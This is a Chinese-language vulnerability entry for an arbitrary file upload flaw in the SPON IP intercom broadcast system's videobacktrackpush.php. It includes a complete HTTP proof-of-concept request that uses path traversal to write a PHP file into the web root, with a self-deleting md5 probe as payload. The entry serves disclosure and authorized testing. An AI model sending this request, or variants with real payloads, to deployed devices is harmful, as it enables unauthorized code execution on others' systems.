---
title: 世邦IP网络对讲广播系统 videobacktrackpush.php 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 世邦IP网络对讲广播系统
published: '2025-03-31'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/ced71eb2-5aa9-4d16-b312-90efedee4a3e
biupoc_url: https://poc.biu.life/ti/wQHMMdIwWucJaSCrPbp2G9nY-C-uKEniPkzJY2k_Jlx3AC2GOenNKVh7sVc8g9EgF-13nnb0fpELpwkBs9wFwVFlberq6b3F5AZQ6pUVp3vincSegm5skHw3UzfxOd3H63IU9Apn-eU9Nsg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1SPON-IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9Fvideobacktrackpush.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/4136751.html
- https://blog.csdn.net/jd_cx/article/details/148086931
- https://www.ddpoc.com/DVB-2024-6199.html
- https://blog.csdn.net/qq_36618918/article/details/135474953
- https://cn-sec.com/archives/3933093.html
- https://www.secevery.com/toBugInfo?id=1862102871606870017
---

# 世邦IP网络对讲广播系统 videobacktrackpush.php 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wQHMMdIwWucJaSCrPbp2G9nY-C-uKEniPkzJY2k_Jlx3AC2GOenNKVh7sVc8g9EgF-13nnb0fpELpwkBs9wFwVFlberq6b3F5AZQ6pUVp3vincSegm5skHw3UzfxOd3H63IU9Apn-eU9Nsg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：世邦IP网络对讲广播系统
- **收录日期**：2025-03-31
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /php/videobacktrackpush.php HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 187
Content-Type: application/x-www-form-urlencoded
User-Agent: Opera/8.54.(X11; Linux i686; fur-IT) Presto/2.9.160 Version/12.00

jsondata[caller]=1&jsondata[callee]=../../../../../../ICPAS/Wnmp/WWW&jsondata[videoname]=IEh1al.php&jsondata[videocontent]=PD9waHAgZWNobyBtZDUoMTAwODY2Nik7dW5saW5rKF9fRklMRV9fKTs/Pg%3d%3d
```

独立文件：[`pocs/2025/2025_世邦ip网络对讲广播系统-videobacktrackpush-php-任意文件上传漏洞.http`](../../pocs/2025/2025_世邦ip网络对讲广播系统-videobacktrackpush-php-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/ced71eb2-5aa9-4d16-b312-90efedee4a3e
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1/%E4%B8%96%E9%82%A6%E9%80%9A%E4%BF%A1SPON-IP%E7%BD%91%E7%BB%9C%E5%AF%B9%E8%AE%B2%E5%B9%BF%E6%92%AD%E7%B3%BB%E7%BB%9Fvideobacktrackpush.php%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/4136751.html
- https://blog.csdn.net/jd_cx/article/details/148086931
- https://www.ddpoc.com/DVB-2024-6199.html
- https://blog.csdn.net/qq_36618918/article/details/135474953
- https://cn-sec.com/archives/3933093.html
- https://www.secevery.com/toBugInfo?id=1862102871606870017
